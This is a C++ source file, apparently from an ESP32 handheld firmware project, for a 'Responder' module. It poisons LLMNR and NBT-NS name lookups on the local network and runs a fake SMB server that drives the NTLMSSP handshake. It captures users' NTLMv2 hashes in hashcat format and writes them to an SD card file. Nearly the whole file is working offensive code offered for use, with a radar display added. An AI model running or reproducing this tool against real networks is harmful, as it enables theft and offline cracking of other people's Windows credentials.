#pragma once
// Responder - faithful port of V1 responder(): LLMNR (UDP 5355 multicast) +
// NBT-NS (UDP 137) name poisoning, then an SMB1/SMB2 server (TCP 445) that runs
// the NTLMSSP challenge/response and captures the NTLMv2 hash in hashcat format
// to /evil/NTLM/ntlm_hashes.txt. Pixel-exact: the fullscreen sweeping radar
// (waiting), the small corner radar + detection blips (active), and the
// NTLM/User/Domain/Client/Query read-out (updateHashUI). Device-agnostic:
// Display/Nav/Storage/radio only, draws direct (V1 used no sprite here).
#include <Arduino.h>
#include <WiFi.h>
#include <WiFiUdp.h>
#include <sys/time.h>
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/storage.h"
#include "../../core/theme.h"
#include "../../core/layout.h"  // responsive lay:: helpers (byte-for-byte on the Cardputer)

namespace evil {

class ResponderModule : public Module {
 public:
  const char* name() const override { return "Responder"; }
  uint32_t    caps() const override { return CAP_WIFI | CAP_SD; }
  uint16_t    heapBudgetK() const override { return 24; }

  bool enter(Context& ctx) override {
    radio().acquire(Radio::WIFI);
    // V1 responder() NEVER touches WiFi mode or connects: it runs on whatever
    // WiFi state already exists (STA joined from the menu, or softAP after an
    // Evil Twin / portal), so it works AP-side too. localIp() returns the STA IP
    // if WL_CONNECTED else softAPIP(). No blocking join here (V1 returns at once).
    // V1 resets ONLY hashCount; lastUser/Domain/Client/QName/QProto persist
    // across sessions (static), so re-entering shows the previous capture.
    hashCount_ = 0; detCount_ = 0; smbActive_ = false;
    if (!nbns_.begin(kNbnsPort))
      Serial.println(F("Error: cannot listen on UDP 137"));
    if (!llmnr_.beginMulticast(IPAddress(224, 0, 0, 252), kLlmnrPort))
      Serial.println(F("Error: LLMNR multicast subscription failed"));
    smb_.begin();
    Serial.println(F("Responder ready - Waiting for NBNS/LLMNR request..."));
    lastAnim_ = 0;
    ctx.display.clear(color::Black);
    return true;
  }

  Tick loop(Context& ctx) override {
    if (ctx.nav == Nav::BACK) { returnToMenu(ctx.display); return Tick::DONE; }
    uint32_t now = millis();
    if (now - lastAnim_ > 250) {
      // V1 three-branch dispatch: ==0 waiting radar; ==1 wipe detCount then
      // active radar (clears blips the moment the first hash lands, re-wiping
      // every tick while count stays 1); >=2 active radar.
      if (hashCount_ == 0)      drawWaiting(ctx.display);
      else if (hashCount_ == 1) { detCount_ = 0; drawActive(ctx.display); }
      else                      drawActive(ctx.display);
      lastAnim_ = now;
    }
    serviceNbns();
    serviceLlmnr();
    serviceSmb(ctx);
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    (void)ctx;
    // V1 exit closes ONLY the listeners (NBNS/LLMNR UDP + SMB:445) and LEAVES
    // WiFi connected (V1 behavior) so a following module keeps the link.
    if (smbClient_) smbClient_.stop();
    smb_.stop(); nbns_.stop(); llmnr_.stop();
    radio().release();
  }

 private:
  static constexpr uint16_t kNbnsPort = 137, kLlmnrPort = 5355;
  static constexpr int RADAR_R = 50, RADAR_MARGIN = 10, MAX_DET = 10, DET_TTL = 60;
  static const uint8_t kSpnego[36];

  struct Det { int x, y, ttl; };

  static inline Color rgb(uint8_t r, uint8_t g, uint8_t b) {
    return (Color)(((r & 0xF8) << 8) | ((g & 0xFC) << 3) | (b >> 3));
  }

  // V1 waitAndReturnToMenu("Return to menu"): clear, text size 1.5 in the menu's
  // unfocused color, draw the centered message, then hold ~1500ms before the
  // kernel redraws the menu (V1 held the same 1500ms, servicing serial DNS).
  void returnToMenu(Display& d) {
    d.clear(color::Black);
    d.setText(theme().menuTextUnfoc, color::Black, lay::title(d));
    const char* msg = "Return to menu";
    d.text((d.width() - d.textWidth(msg)) / 2, (d.height() - lay::px(d, 12)) / 2, msg);
    d.flush();
    uint32_t t0 = millis();
    while (millis() - t0 < 1500) delay(50);
  }

  IPAddress localIp() {
    if (WiFi.status() == WL_CONNECTED) {
      IPAddress ip = WiFi.localIP();
      if (ip && ip != IPAddress(0, 0, 0, 0)) return ip;
    }
    if (WiFi.getMode() & WIFI_MODE_AP) {
      IPAddress ip = WiFi.softAPIP();
      if (ip && ip != IPAddress(0, 0, 0, 0)) return ip;
    }
    return IPAddress(0, 0, 0, 0);
  }

  uint64_t winTimestamp() {
    const uint64_t EPOCH = 11644473600ULL;
    struct timeval tv; gettimeofday(&tv, NULL);
    return ((tv.tv_sec + EPOCH) * 10000000ULL + (tv.tv_usec * 10ULL));
  }

  void decodeNetBIOS(const uint8_t* enc32, char* out, size_t n) {
    out[0] = '\0';
    uint8_t raw[16];
    for (int i = 0; i < 16; ++i) {
      uint8_t c1 = enc32[2 * i], c2 = enc32[2 * i + 1];
      uint8_t hi = (c1 >= 'A' && c1 <= 'P') ? (c1 - 'A') : 0;
      uint8_t lo = (c2 >= 'A' && c2 <= 'P') ? (c2 - 'A') : 0;
      raw[i] = (hi << 4) | lo;
    }
    char nm[16]; memcpy(nm, raw, 15); nm[15] = '\0';
    int e = 14; while (e >= 0 && nm[e] == ' ') e--; nm[e + 1] = '\0';
    snprintf(out, n, "%s<%02X>", nm, raw[15]);
  }

  // ---- detection blips + radar (pixel-exact V1) ----
  void addDetection(int cx, int cy, int r, float angle) {
    static int cc = 0;
    if (++cc % 3 != 0) return;
    float dist = random(r / 2, r);
    Det p = { (int)(cx + cosf(angle) * dist), (int)(cy + sinf(angle) * dist), DET_TTL };
    if (detCount_ < MAX_DET) det_[detCount_++] = p;
    else { for (int i = 1; i < detCount_; i++) det_[i - 1] = det_[i]; det_[detCount_ - 1] = p; }
  }

  void drawWaiting(Display& d) {
    static float angle = 0.0f;
    const Color GREY = 0x7BEF;
    d.setText(color::White, color::Black, lay::title(d));
    d.text(lay::px(d, 5), lay::px(d, 5), d.width() < 240 ? "Wait LLMNR/NBNS" : "Waiting for LLMNR or NBNS");
    int w = d.width(), h = d.height();
    int cx = w / 2, cy = lay::px(d, RADAR_R + RADAR_MARGIN + 10), r = lay::px(d, RADAR_R);
    radCx_ = cx; radCy_ = cy; radR_ = r; radAng_ = angle;
    d.fillCircle(cx, cy, r + lay::px(d, 2), color::Black);
    d.drawCircle(cx, cy, r, GREY); d.drawCircle(cx, cy, r * 2 / 3, GREY); d.drawCircle(cx, cy, r / 3, GREY);
    d.drawLine(cx - r, cy, cx + r, cy, GREY); d.drawLine(cx, cy - r, cx, cy + r, GREY);
    d.drawLine(cx, cy, (int)(cx + cosf(angle) * r), (int)(cy + sinf(angle) * r), color::Green);
    angle += 0.1f; if (angle >= 2 * PI) angle -= 2 * PI;
    drawBlips(d, lay::px(d, 3));
    int yp = h - lay::px(d, 12); d.fillRect(0, yp, w, lay::px(d, 12), color::Black);
    d.setText(color::White, color::Black, lay::body(d));
    String s = "Request: " + lastQName_; d.text(lay::px(d, 2), yp, s.c_str());
  }

  void drawActive(Display& d) {
    static float angle = 0.0f;
    const Color GREY = 0x7BEF;
    int w = d.width(); const int sr = 15, m = 4;
    int cx = w - lay::px(d, sr) - lay::px(d, m), cy = lay::px(d, sr + m), r = lay::px(d, sr);
    radCx_ = cx; radCy_ = cy; radR_ = r; radAng_ = angle;
    d.fillCircle(cx, cy, r + lay::px(d, 1), color::Black);
    d.drawCircle(cx, cy, r, GREY); d.drawCircle(cx, cy, r * 2 / 3, GREY); d.drawCircle(cx, cy, r / 3, GREY);
    d.drawLine(cx - r, cy, cx + r, cy, GREY); d.drawLine(cx, cy - r, cx, cy + r, GREY);
    d.drawLine(cx, cy, (int)(cx + cosf(angle) * r), (int)(cy + sinf(angle) * r), color::Green);
    angle += 0.15f; if (angle >= 2 * PI) angle -= 2 * PI;
    drawBlips(d, lay::px(d, 2));
  }

  void drawBlips(Display& d, int rad) {
    for (int i = 0; i < detCount_; i++) {
      Det& p = det_[i];
      float fade = (float)p.ttl / DET_TTL;
      d.fillCircle(p.x, p.y, rad, rgb(173 * fade, 255 * fade, 47 * fade));
      if (--p.ttl <= 0) { for (int j = i; j < detCount_ - 1; j++) det_[j] = det_[j + 1]; detCount_--; i--; }
    }
  }

  void drawHashUI(Display& d) {
    d.clear(color::Black);
    char n[12]; snprintf(n, sizeof n, "%d", hashCount_);
    drawPair(d, lay::px(d, 5), "NTLM: ",  n);
    drawPair(d, lay::px(d, 30), "User: ",   lastUser_.c_str());
    drawPair(d, lay::px(d, 55), "Domain: ", lastDomain_.c_str());
    drawPair(d, lay::px(d, 80), "Client: ", lastClient_.c_str());
    String q = lastQProto_ + ": ";
    drawPair(d, lay::px(d, 105), q.c_str(), lastQName_.c_str());
  }
  void drawPair(Display& d, int y, const char* label, const char* val) {
    d.setText(color::White, color::Black, 1.3f * lay::scale(d));
    d.text(lay::px(d, 5), y, label);
    d.setText(color::White, color::Black, lay::big(d));
    d.text(lay::px(d, 5) + (int)(strlen(label) * lay::px(d, 9)), y, val);
  }

  // ---- NTLM Type2 challenge blob (verbatim V1) ----
  void buildType2(uint8_t* challenge, uint8_t* buf, uint16_t* len) {
    const char* nbName = "EVIL-M5Project"; const char* nbDom = "EVILGROUP"; const char* dns = "EVIL.LOCAL";
    uint8_t av[512]; int off = 0;
    auto add = [&](uint16_t t, const char* data) {
      int l = strlen(data);
      av[off++] = t & 0xFF; av[off++] = (t >> 8) & 0xFF; av[off++] = (l * 2) & 0xFF; av[off++] = ((l * 2) >> 8) & 0xFF;
      for (int i = 0; i < l; i++) { av[off++] = data[i]; av[off++] = 0x00; }
    };
    add(0x0001, nbName); add(0x0002, nbDom); add(0x0003, nbName); add(0x0004, dns); add(0x0005, dns);
    av[off++] = 0x07; av[off++] = 0x00; av[off++] = 0x08; av[off++] = 0x00;
    uint64_t ts = winTimestamp(); memcpy(av + off, &ts, 8); off += 8;
    av[off++] = 0x00; av[off++] = 0x00; av[off++] = 0x00; av[off++] = 0x00;
    const int HDR = 48;
    memcpy(buf, "NTLMSSP\0", 8);
    buf[8] = 0x02; buf[9] = 0x00; buf[10] = buf[11] = 0x00;
    uint16_t tl = strlen(nbName) * 2;
    buf[12] = tl & 0xFF; buf[13] = (tl >> 8) & 0xFF; buf[14] = buf[12]; buf[15] = buf[13];
    *(uint32_t*)(buf + 16) = HDR;
    *(uint32_t*)(buf + 20) = 0xE2898215;
    memcpy(buf + 24, challenge, 8); memset(buf + 32, 0, 8);
    uint16_t avl = off; *(uint16_t*)(buf + 40) = avl; *(uint16_t*)(buf + 42) = avl;
    *(uint32_t*)(buf + 44) = HDR + tl;
    for (size_t i = 0; i < strlen(nbName); i++) { buf[HDR + 2 * i] = nbName[i]; buf[HDR + 2 * i + 1] = 0x00; }
    memcpy(buf + HDR + tl, av, avl);
    *len = HDR + tl + avl;
  }

  // ---- NTLMv2 hash extraction -> hashcat, saved via Storage (verbatim V1) ----
  void extractHash(uint8_t* pkt, uint32_t smbLen, uint8_t* ntlm) {
    auto le16 = [](uint8_t* p) -> uint16_t { return p[0] | (p[1] << 8); };
    auto le32 = [](uint8_t* p) -> uint32_t { return p[0] | (p[1] << 8) | (p[2] << 16) | (p[3] << 24); };
    uint32_t base = ntlm - pkt;
    if ((uint64_t)base + 52 > smbLen) return;   // the Type-3 security-buffer header (ntlm+20..51) must be in-packet
    uint16_t ntLen = le16(ntlm + 20); uint32_t ntOff = le32(ntlm + 24);
    uint16_t domLen = le16(ntlm + 28); uint32_t domOff = le32(ntlm + 32);
    uint16_t usrLen = le16(ntlm + 36); uint32_t usrOff = le32(ntlm + 40);
    uint16_t wsLen = le16(ntlm + 44); uint32_t wsOff = le32(ntlm + 48);
    auto u16 = [&](uint32_t o, uint16_t l) -> String {
      String s = ""; if ((uint64_t)base + o + l > smbLen) return s;   // uint64 math: attacker 32-bit o must not wrap
      for (uint16_t i = 0; i < l; i += 2) s += (char)pkt[base + o + i]; return s;
    };
    String domain = u16(domOff, domLen), username = u16(usrOff, usrLen), ws = u16(wsOff, wsLen);
    char ch[17]; for (int i = 0; i < 8; ++i) sprintf(ch + 2 * i, "%02X", challenge_[i]); ch[16] = '\0';
    if ((uint64_t)base + ntOff + ntLen > smbLen) return;   // bound the NT-response read like u16() (attacker ntOff/ntLen -> ~64KB OOB)
    String rh; for (uint16_t i = 0; i < ntLen; ++i) { char h[3]; sprintf(h, "%02X", pkt[base + ntOff + i]); rh += h; }
    String proof = rh.substring(0, 32), blob = rh.substring(32);
    String fh = "------------------------------------\n Client : " + lastClient_ + " \n" +
                username + "::" + domain + ":" + String(ch) + ":" + proof + ":" + blob;
    Serial.println(F("------- Captured NTLMv2 Hash -------"));
    Serial.println(fh);
    Serial.println(F("------------------------------------"));
    if (storage().appendLine("/evil/NTLM/ntlm_hashes.txt", fh))
      Serial.println(F("→ Hash saved to /ntlm_hashes.txt"));
    hashCount_++; lastUser_ = username; lastDomain_ = domain; lastClient_ = ws;
    needHashUI_ = true;
  }

  // ---- NBNS poisoner ----
  void serviceNbns() {
    int ps = nbns_.parsePacket();
    if (ps <= 0) return;
    uint8_t buf[100]; int len = nbns_.read(buf, sizeof(buf));
    if (len < 50) return;
    uint16_t flags = (buf[2] << 8) | buf[3], qd = (buf[4] << 8) | buf[5];
    uint16_t qt = (buf[len - 4] << 8) | buf[len - 3], qc = (buf[len - 2] << 8) | buf[len - 1];
    if ((flags & 0x8000) || qd < 1 || qt != 0x0020 || qc != 0x0001) return;
    if (len < 46 || buf[12] != 0x20) return;
    char nb[40]; decodeNetBIOS(buf + 13, nb, sizeof(nb));
    lastQProto_ = "NBNS"; lastQName_ = nb;
    Serial.printf("[NBNS] Query for %s from %s\n", nb, nbns_.remoteIP().toString().c_str());
    uint8_t r[80]; r[0] = buf[0]; r[1] = buf[1]; r[2] = 0x84; r[3] = 0x00;
    r[4] = 0; r[5] = 0; r[6] = 0; r[7] = 1; r[8] = 0; r[9] = 0; r[10] = 0; r[11] = 0;
    memcpy(r + 12, buf + 12, 34);
    r[46] = 0; r[47] = 0x20; r[48] = 0; r[49] = 1;
    r[50] = 0; r[51] = 0; r[52] = 0; r[53] = 0x3C; r[54] = 0; r[55] = 6; r[56] = 0; r[57] = 0;
    IPAddress ip = localIp(); r[58] = ip[0]; r[59] = ip[1]; r[60] = ip[2]; r[61] = ip[3];
    nbns_.beginPacket(nbns_.remoteIP(), nbns_.remotePort()); nbns_.write(r, 62); nbns_.endPacket();
    addDetection(radCx_, radCy_, radR_, radAng_);
    Serial.println(F("Answer NBNS send."));
  }

  // ---- LLMNR poisoner ----
  void serviceLlmnr() {
    int ps = llmnr_.parsePacket();
    if (ps <= 0) return;
    uint8_t buf[300]; int len = llmnr_.read(buf, sizeof(buf));
    Serial.printf("[LLMNR] paquet %d octets received\n", len);
    if (len < 12) return;
    uint16_t flags = (buf[2] << 8) | buf[3], qd = (buf[4] << 8) | buf[5], an = (buf[6] << 8) | buf[7];
    if ((flags & 0x8000) || qd == 0 || an != 0) return;
    uint8_t nl = buf[12];
    if (nl == 0 || nl >= 64 || (13 + nl + 4) > len || buf[13 + nl] != 0x00) return;
    const uint8_t* qp = buf + 13 + nl + 1;
    uint16_t qt = (qp[0] << 8) | qp[1], qc = (qp[2] << 8) | qp[3];
    char qn[65]; memcpy(qn, buf + 13, nl); qn[nl] = '\0';
    Serial.printf("[LLMNR] Query « %s », type 0x%04X\n", qn, qt);
    lastQName_ = qn; lastQProto_ = "LLMNR";
    bool isA = (qt == 0x0001), isAAAA = (qt == 0x001C);
    if ((!isA && !isAAAA) || qc != 0x0001) return;
    uint16_t ql = 1 + nl + 1 + 2 + 2; uint8_t r[350];
    r[0] = buf[0]; r[1] = buf[1]; r[2] = 0x84; r[3] = 0x00;
    r[4] = 0; r[5] = 1; r[6] = 0; r[7] = 1; r[8] = r[9] = 0; r[10] = r[11] = 0;
    memcpy(r + 12, buf + 12, ql);
    uint16_t ao = 12 + ql;
    r[ao] = 0xC0; r[ao + 1] = 0x0C; r[ao + 2] = qp[0]; r[ao + 3] = qp[1];
    r[ao + 4] = 0; r[ao + 5] = 1; r[ao + 6] = 0; r[ao + 7] = 0; r[ao + 8] = 0; r[ao + 9] = 0x1E;
    IPAddress ip = localIp();
    if (isA) {
      r[ao + 10] = 0; r[ao + 11] = 4;
      r[ao + 12] = ip[0]; r[ao + 13] = ip[1]; r[ao + 14] = ip[2]; r[ao + 15] = ip[3];
      llmnr_.beginPacket(llmnr_.remoteIP(), llmnr_.remotePort()); llmnr_.write(r, ao + 16); llmnr_.endPacket();
    } else {
      r[ao + 10] = 0; r[ao + 11] = 0x10; memset(r + ao + 12, 0, 10);
      r[ao + 22] = 0xFF; r[ao + 23] = 0xFF;
      r[ao + 24] = ip[0]; r[ao + 25] = ip[1]; r[ao + 26] = ip[2]; r[ao + 27] = ip[3];
      llmnr_.beginPacket(llmnr_.remoteIP(), llmnr_.remotePort()); llmnr_.write(r, ao + 28); llmnr_.endPacket();
    }
    addDetection(radCx_, radCy_, radR_, radAng_);
    Serial.println(F("[LLMNR] → answer send"));
  }

  // ---- SMB1/SMB2 NTLM capture state machine ----
  void serviceSmb(Context& ctx) {
    if (!smbActive_) {
      WiFiClient nc = smb_.available();
      if (nc) { smbClient_ = nc; smbActive_ = true; sessionId_ = 0;
        Serial.println(F("SMB connection received, starting the SMB2 negotiation...")); }
    }
    if (smbActive_ && smbClient_.connected()) {
      smbClient_.setTimeout(100);
      if (smbClient_.available() >= 4) {
        uint8_t nb[4];
        if (smbClient_.read(nb, 4) == 4) {
          uint32_t sl = ((uint32_t)nb[1] << 16) | ((uint32_t)nb[2] << 8) | nb[3];
          if (sl != 0) {
            uint8_t* pk = (uint8_t*)malloc(sl);
            if (!pk) { Serial.println(F("Not enough memory for SMB")); smbClient_.stop(); smbActive_ = false; }
            else {
              if (smbClient_.read(pk, sl) == (int)sl) {
                if (sl >= 64 && pk[0] == 0xFE && pk[1] == 'S' && pk[2] == 'M' && pk[3] == 'B')
                  handleSmb2(pk, sl);
                else if (sl >= 4 && pk[0] == 0xFF && pk[1] == 'S' && pk[2] == 'M' && pk[3] == 'B') {
                  Serial.println(F("Paquet SMBv1 received."));
                  handleSmb1(pk, sl);
                }
              }
              free(pk);
            }
          }
        }
      }
    }
    if (smbActive_ && !smbClient_.connected()) { smbClient_.stop(); smbActive_ = false;
      Serial.println(F("Client SMB disconnected.")); }
    if (needHashUI_) { drawHashUI(ctx.display); needHashUI_ = false; lastAnim_ = millis(); }
  }

  void handleSmb2(uint8_t* pk, uint32_t sl) {
    uint16_t cmd = pk[12] | (pk[13] << 8);
    if (cmd == 0x0000) {                 // NEGOTIATE
      Serial.println(F("SMB2 Negotiate request received."));
      uint8_t r[133] = {0}; r[0] = 0x00; memcpy(r + 4, pk, 64);  // packet is 4+64+65=133 bytes (was r[128], 5 short)
      r[4 + 16] = pk[16] | 0x01; *(uint32_t*)(r + 4 + 8) = 0;
      r[4 + 14] = pk[14]; r[4 + 15] = pk[15];
      if (r[4 + 14] == 0 && r[4 + 15] == 0) { r[4 + 14] = 1; r[4 + 15] = 0; }
      memset(r + 4 + 40, 0, 8);
      r[4 + 64] = 0x41; r[4 + 65] = 0; r[4 + 66] = 0x01; r[4 + 67] = 0;
      r[4 + 68] = 0x10; r[4 + 69] = 0x02; r[4 + 70] = 0; r[4 + 71] = 0;
      uint8_t mac[6]; WiFi.macAddress(mac); memset(r + 4 + 72, 0, 16); memcpy(r + 4 + 72, mac, 6);
      *(uint32_t*)(r + 4 + 88) = 0; *(uint32_t*)(r + 4 + 92) = 0x00010000;
      *(uint32_t*)(r + 4 + 96) = 0x00010000; *(uint32_t*)(r + 4 + 100) = 0x00010000;
      memset(r + 4 + 104, 0, 16); r[4 + 120] = 0; r[4 + 121] = 0; r[4 + 122] = 0; r[4 + 123] = 0;
      uint32_t n = 64 + 65; r[1] = (n >> 16); r[2] = (n >> 8); r[3] = n;
      smbClient_.write(r, 4 + n);
      Serial.println(F("SMB2 Negotiate answer send (Dialect SMB2.1)."));
    } else if (cmd == 0x0001) {          // SESSION SETUP
      int ni = -1;
      for (uint32_t i = 0; i + 7 < sl; ++i) if (memcmp(pk + i, "NTLMSSP", 7) == 0) { ni = i; break; }
      if (ni < 0 || ni + 8 >= (int)sl) return;
      uint8_t mt = pk[ni + 8];
      if (mt == 1) {
        Serial.println(F("NTLMSSP Type 1 received, sending Type 2 (challenge)..."));
        uint8_t t2[512]; uint16_t t2l = 0;
        for (int i = 0; i < 8; ++i) challenge_[i] = esp_random() & 0xFF;
        buildType2(challenge_, t2, &t2l);
        sessionId_ = ((uint64_t)esp_random() << 32) | esp_random(); if (!sessionId_) sessionId_ = 1;
        uint8_t r[600] = {0}; r[0] = 0x00; memcpy(r + 4, pk, 64);
        r[4 + 16] = pk[16] | 0x01; *(uint32_t*)(r + 4 + 8) = 0xC0000016;
        r[4 + 14] = pk[14]; r[4 + 15] = pk[15]; *(uint64_t*)(r + 4 + 40) = sessionId_;
        r[4 + 64] = 0x09; r[4 + 65] = 0; r[4 + 66] = 0; r[4 + 67] = 0;
        *(uint16_t*)(r + 4 + 68) = 0x48; *(uint16_t*)(r + 4 + 70) = t2l;
        r[4 + 72] = r[4 + 73] = 0; memcpy(r + 4 + 72, t2, t2l);
        uint32_t n = 64 + 9 + t2l; r[1] = (n >> 16); r[2] = (n >> 8); r[3] = n;
        smbClient_.write(r, 4 + n);
        Serial.println(F("Type 2 dynamique send. Waiting for Type 3..."));
      } else if (mt == 3) {
        Serial.println(F("NTLMSSP Type 3 received, checking for hash..."));
        extractHash(pk, sl, pk + ni);
        uint8_t r[100]; r[0] = 0x00; memcpy(r + 4, pk, 64);
        r[4 + 16] = pk[16] | 0x01; *(uint32_t*)(r + 4 + 8) = 0; *(uint64_t*)(r + 4 + 40) = sessionId_;
        r[4 + 64] = 0x09; r[4 + 65] = 0; r[4 + 66] = 0; r[4 + 67] = 0;
        r[4 + 68] = 0x48; r[4 + 69] = 0; r[4 + 70] = 0; r[4 + 71] = 0; r[4 + 72] = r[4 + 73] = 0;
        uint32_t n = 64 + 9; r[1] = (n >> 16); r[2] = (n >> 8); r[3] = n;
        smbClient_.write(r, 4 + n); smbClient_.stop(); smbActive_ = false;
        Serial.println(F("Session SMB finnished."));
      }
    } else if (cmd == 0x0003) {
      Serial.println(F("Receive Tree Connect (ressource acces). End of session."));
      smbClient_.stop(); smbActive_ = false;
    }
  }

  void handleSmb1(uint8_t* pk, uint32_t len) {
    if (len < 35) return;              // SMB1 header (32) + word-count + byte-count low byte must be in-packet
    uint8_t cmd = pk[4];
    if (cmd == 0x72) {
      uint16_t bcc = pk[33] | (pk[34] << 8);
      const uint8_t* d = pk + 35; const uint8_t* end = d + bcc; bool smb2 = false;
      const uint8_t* lim = pk + len; if (end > lim) end = lim;   // clamp attacker byte-count to the packet
      while (d < end && *d == 0x02) {
        const char* nm = (const char*)(d + 1);
        size_t avail = (const char*)end - nm;                    // bytes left for a NUL-terminated name
        size_t nl = strnlen(nm, avail);
        if (nl == avail) break;                                  // name not NUL-terminated inside the packet
        if (nl >= 5 && strncmp(nm, "SMB 2", 5) == 0) { smb2 = true; break; }
        d += 2 + nl;                                             // always advances >=2 (forward progress)
      }
      if (smb2) sendSmb2FromSmb1(); else sendSmb1Negotiate(pk);
      return;
    }
    if (cmd == 0x73) {
      if (len < 47) return;            // need pk[45],pk[46] (the 16-bit security-blob offset)
      uint16_t ao = *(uint16_t*)(pk + 45); uint8_t* ntlm = pk + ao;
      if (len > (uint32_t)ao + 8 && memcmp(ntlm, "NTLMSSP", 7) == 0) {  // bound-check BEFORE the pk+ao deref
        uint8_t t = ntlm[8];
        if (t == 1) sendSmb1Type2(pk);
        else if (t == 3) { extractHash(pk, len, ntlm); smbClient_.stop(); smbActive_ = false; }
      }
    }
  }

  void sendSmb1Type2(uint8_t* req) {
    uint8_t t2[512]; uint16_t t2l = 0;
    for (int i = 0; i < 8; ++i) challenge_[i] = esp_random() & 0xFF;
    buildType2(challenge_, t2, &t2l);
    uint8_t r[512] = {0}; memcpy(r + 4, req, 32);
    r[4 + 4] = 0x73; r[4 + 9] = 0x80;
    *(uint16_t*)(r + 4 + 10) = 0x8000 | 0x4000 | 0x0800 | 0x0008;
    *(uint32_t*)(r + 4 + 5) = 0xC0000016;
    r[4 + 32] = 4; r[4 + 33] = 0; r[4 + 34] = r[4 + 35] = 0;
    *(uint16_t*)(r + 4 + 38) = t2l; *(uint16_t*)(r + 4 + 40) = t2l;
    memcpy(r + 4 + 42, t2, t2l);
    uint32_t tot = 4 + 42 + t2l; r[0] = 0; r[1] = (tot - 4) >> 16; r[2] = (tot - 4) >> 8; r[3] = (tot - 4);
    smbClient_.write(r, tot);
  }

  void sendSmb1Negotiate(uint8_t* req) {
    uint8_t r[256] = {0}; r[0] = 0x00; memcpy(r + 4, req, 32);
    r[4 + 4] = 0x72; r[4 + 9] = 0x80;
    *(uint16_t*)(r + 4 + 10) = 0x8000 | 0x4000 | 0x0800 | 0x0008;
    *(uint32_t*)(r + 4 + 5) = 0;
    const uint8_t WC = 17; r[4 + 32] = WC; uint8_t* p = r + 4 + 33;
    *(uint16_t*)(p + 0) = 0; *(uint8_t*)(p + 2) = 0x03; *(uint16_t*)(p + 3) = 0x0100;
    *(uint16_t*)(p + 5) = 1; *(uint32_t*)(p + 7) = 0x00010000; *(uint32_t*)(p + 11) = 0x00010000;
    *(uint32_t*)(p + 15) = 0; *(uint32_t*)(p + 19) = 0x8000005C; *(uint64_t*)(p + 23) = 0;
    *(uint16_t*)(p + 31) = 0; *(p + 33) = 0;
    uint16_t bcc = sizeof(kSpnego);
    *(uint16_t*)(r + 4 + 33 + WC * 2) = bcc;
    memcpy(r + 4 + 33 + WC * 2 + 2, kSpnego, bcc);
    uint32_t tot = 4 + 33 + WC * 2 + 2 + bcc;
    r[1] = (tot - 4) >> 16; r[2] = (tot - 4) >> 8; r[3] = (tot - 4);
    smbClient_.write(r, tot);
  }

  void sendSmb2FromSmb1() {
    uint8_t r[256] = {0}; r[0] = 0x00; uint8_t* h = r + 4;
    h[0] = 0xFE; h[1] = 'S'; h[2] = 'M'; h[3] = 'B'; h[4] = 0x40; h[5] = 0;
    h[6] = h[7] = 0; h[8] = h[9] = h[10] = h[11] = 0; h[12] = 0; h[13] = 0; h[14] = 1; h[15] = 0;
    *(uint32_t*)(h + 16) = 1; *(uint32_t*)(h + 20) = 0; *(uint64_t*)(h + 24) = 0;
    *(uint32_t*)(h + 32) = 0x0000FEFF; *(uint32_t*)(h + 36) = 0; *(uint64_t*)(h + 40) = 0; memset(h + 48, 0, 16);
    uint8_t* p = h + 64; p[0] = 0x41; p[1] = 0; p[2] = 0x01; p[3] = 0; p[4] = 0x02; p[5] = 0x02; p[6] = p[7] = 0;
    for (int i = 0; i < 16; i++) p[8 + i] = esp_random() & 0xFF;
    *(uint32_t*)(p + 24) = 0; *(uint32_t*)(p + 28) = 0x00010000; *(uint32_t*)(p + 32) = 0x00010000;
    *(uint32_t*)(p + 36) = 0x00010000; memset(p + 40, 0, 16); *(uint16_t*)(p + 56) = 0; *(uint16_t*)(p + 58) = 0;
    uint32_t tot = 4 + 64 + 65; r[1] = (tot - 4) >> 16; r[2] = (tot - 4) >> 8; r[3] = (tot - 4);
    smbClient_.write(r, tot);
  }

  // state
  int hashCount_ = 0, detCount_ = 0;
  // V1 keeps these as file-scope globals that persist across Responder sessions;
  // static mirrors that so re-entering shows the previous capture (not blank).
  static String lastUser_, lastDomain_, lastClient_, lastQName_, lastQProto_;
  WiFiUDP nbns_, llmnr_;
  WiFiServer smb_{445};
  WiFiClient smbClient_;
  bool smbActive_ = false, needHashUI_ = false;
  uint64_t sessionId_ = 0;
  uint8_t challenge_[8] = {0};
  Det det_[MAX_DET];
  int radCx_ = 0, radCy_ = 0, radR_ = RADAR_R; float radAng_ = 0;
  uint32_t lastAnim_ = 0;
};

inline String ResponderModule::lastUser_;
inline String ResponderModule::lastDomain_;
inline String ResponderModule::lastClient_;
inline String ResponderModule::lastQName_;
inline String ResponderModule::lastQProto_;

inline const uint8_t ResponderModule::kSpnego[36] = {
  0x60, 0x3A, 0x06, 0x06, 0x2B, 0x06, 0x01, 0x05, 0x05, 0x02,
  0xA0, 0x30, 0x30, 0x2E, 0x06, 0x0A, 0x2B, 0x06, 0x01, 0x04,
  0x01, 0x82, 0x37, 0x02, 0x02, 0x0A, 0xA2, 0x20, 0x30, 0x1E,
  0x02, 0x01, 0x02, 0x02, 0x01, 0x00
};

}  // namespace evil
